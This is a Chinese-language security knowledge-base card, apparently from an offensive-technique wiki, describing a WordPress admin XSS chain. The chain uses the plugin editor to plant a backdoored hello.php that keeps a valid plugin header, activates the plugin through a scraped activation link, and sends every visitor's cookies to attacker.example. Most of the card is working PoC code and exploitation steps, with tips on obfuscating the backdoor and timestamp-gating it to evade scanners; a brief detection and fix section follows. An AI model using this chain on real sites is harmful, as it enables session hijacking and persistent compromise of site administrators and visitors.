---
id: web-generic-xss-wordpress-plugin-editor-backdoor-plugin-activate
title: WordPress 后台 XSS 经 plugin-editor 写带合法插件头的 hello.php 后门：缺插件头不被识别，写好后从 plugins.php 抓激活链接启用，访问首页即向攻击者 XHR 外带 Cookie
type: scenario
domain: web
path: web/generic/xss
technique: wordpress-plugin-editor-persistent-backdoor-plugin-activation
tags:
- xss
- wordpress
- plugin-editor
- persistence
- backdoor
- plugin-activation
- nonce
- xhr
- wp-admin
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:17:38+08:00'
  notes: 已对照原文核对：合法插件头加 script 外带 Cookie 的写法、从 plugins.php 抓激活链接 GET 启用、2 秒跳回及原文优化说明均一致（截图 09/10）；与「plugin-editor 写 phpinfo 读 HttpOnly」卡共用入口但终点不同（持久化激活对一次性 phpinfo 读 Cookie），非同一利用链。
url: /docs/web/generic/xss/web-generic-xss-wordpress-plugin-editor-backdoor-plugin-activate/
draft: false
kb_aliases:
- WordPress 插件后门 XSS
- hello.php 后门插件
- plugin-editor 持久化
- WordPress 插件激活链接
- XSS 持久后门
---

## 一句话结论

WordPress 后台 XSS 用 plugin-editor 改写 `hello.php` 时，若把文件整体换成 `<?php phpinfo();?>`，因为缺少插件头，WordPress 不再把它当插件、也不能在插件页启用（原文：“同样的不被识别为插件”）。要持久化就写一份保留合法插件头（`Plugin Name: Hello Dolly`、`Version: 1.6`）的文件并附加 `<script>` XHR 外带 `$_COOKIE`；随后 XSS 从 `wp-admin/plugins.php` 抓出 `data-plugin="hello.php...` 的激活链接并 GET 激活，2 秒后跳回 `wp-admin/`——插件启用后随页面加载，访问首页即向攻击者外带所有 Cookie。

## 原理

- **插件识别**：WordPress 靠文件头注释（`Plugin Name:`、`Version:` 等）识别插件。原文先前把 `hello.php` 改成 `<?php phpinfo();?>` 只能拿来读 phpinfo，插件列表不认它是插件；把内容改回合法头格式后才能在 `plugins.php` 的插件列表里看到并启用。
- **合法最小骨架（原文）**：
  ```php
  <?php
  /*
  Plugin Name: Hello Dolly
  Version: 1.6
  */
  ?>
  ```
- **后门内容（原文）**：在骨架后追加 `<script>`，XHR POST 到攻击者，值为 `<?php echo urlencode(implode('#', $_COOKIE))?>`；被加载时在页面输出，每次访问触发。
- **“全站包含”**：原文称该默认插件在启用状态下“会被各个页面所包含”（截图 09/10 见请求序列），所以启用后访问首页即触发。
- **激活流程**：写完后 XSS GET `wp-admin/plugins.php`，用 `/(data-plugin="hello.php)[...]+/` 与 `/plugins.php([\w.?=&;]+)/` 正则从页面取到启用链接（含 `action=activate&plugin=hello.php...`），GET 它；再 `setTimeout('location.href='+url+'wp-admin/',2000)` 跳回后台。
- **写入请求**：与改写 phpinfo 相同——先 GET `wp-admin/plugin-editor.php?file=hello.php` 用 `/nonce" value="([^"]*?)"/` 取 `_wpnonce`，再 POST `_wpnonce=...&newcontent=<urlencode 的完整 hello.php 内容>&action=update&file=hello.php`；原文的完整版把整段 newcontent 做了 urlencode。
- **原文提到的优化**：通过 XSS 平台下发时间戳，与本地时间比对，不符合就不执行（避免管理员多次进后台导致平台被刷）；用混淆把代码藏进原代码，避免安全工具站内扫描发现。

## 触发条件

- WordPress 管理后台 `plugin-editor.php` 可用（未 `DISALLOW_FILE_EDIT`）。
- wp-admin 同源 XSS 在管理员会话下执行（原文为后台反射型 XSS）。
- 站点存在可编辑的插件文件（如默认的 `hello.php`）。
- 攻击者能接收外带数据。

## 利用步骤

1. 取得 wp-admin 同源 XSS 并在管理员会话触发。
2. GET `wp-admin/plugin-editor.php?file=hello.php` 读 `_wpnonce`。
3. POST `_wpnonce=<nonce>&newcontent=<带插件头 + <script>XHR 的 hello.php>&action=update&file=hello.php`。
4. GET `wp-admin/plugins.php`，正则抓 `data-plugin="hello.php` 对应的启用链接并 GET 它（启用插件）。
5. 跳回 `wp-admin/`；之后访问首页/后台时插件被加载，`<script>` 外带 `$_COOKIE`。
6. 用外带的管理员 Cookie 重放会话。

## PoC

```html
<!-- 写入的 hello.php（原文示意） -->
<?php
/*
Plugin Name: Hello Dolly
Version: 1.6
*/
?>
<script>
var d = new XMLHttpRequest();
d.open('POST', 'http://attacker.example/', true);
d.setRequestHeader('Content-type','application/x-www-form-urlencoded');
d.send('cookie=<?php echo urlencode(implode('#', $_COOKIE))?>');
</script>
```

```javascript
// 写入后从 plugins.php 抓启用链接并激活（原文思路）
c = new XMLHttpRequest();
c.open('GET', url + 'wp-admin/plugins.php', 0);
c.send();
sss = /(data-plugin="hello.php)[\w\s"'<>=\-]+/.exec(c.responseText);
sss = /plugins.php([\w.?=&;]+)/.exec(sss)[0];
d = new XMLHttpRequest();
d.open('GET', url + 'wp-admin/' + sss, 0);
d.send();
setTimeout('location.href=' + url + 'wp-admin/', 2000);
```

## 变体与关联

- 变体：后门也可写在主题文件/其它插件文件（[[web-php-wordpress-admin-weak-password-theme-editor-rce]]）；或改用 `update.php?action=install-plugin` 直接安装插件（[[web-generic-xss-wordpress-update-php-install-plugin-nonce]]）。
- 相关：[[web-generic-xss-wordpress-plugin-editor-write-phpinfo-read-httponly-cookie]]（同一编辑器的即时信息窃取版）、[[web-generic-xss-wordpress-gutenberg-shortcode-entity-decode-stored-xss]]、[[web-generic-xss-wordpress-oembed-iframe-title-attribute-breakout]]、[[web-generic-xss-admin-session-csrf-file-upload-edit-rce]]（后台 XSS 借会话写文件）、[[web-generic-xss-wordpress-referrers-rangeend-rangestart-reflected-cve-2017-10991]]。
- 边界：`DISALLOW_FILE_EDIT` 为 true 时不成立；插件头格式错误时 WP 不识别；文件编辑器不可用/无写权限时失败。

## 检测与防御

- 修复：`define('DISALLOW_FILE_EDIT', true);`；修复后台 XSS（输出转义、CSP）；限制插件/主题安装权限。
- 检测：`plugin-editor.php` 的 update 请求 `newcontent` 含 `Plugin Name`/`<script>`/`$_COOKIE`；`plugins.php?action=activate&plugin=hello.php` 的异常自动激活；`hello.php` 内容变化（文件完整性）；前台页面出现向外域发 XHR。
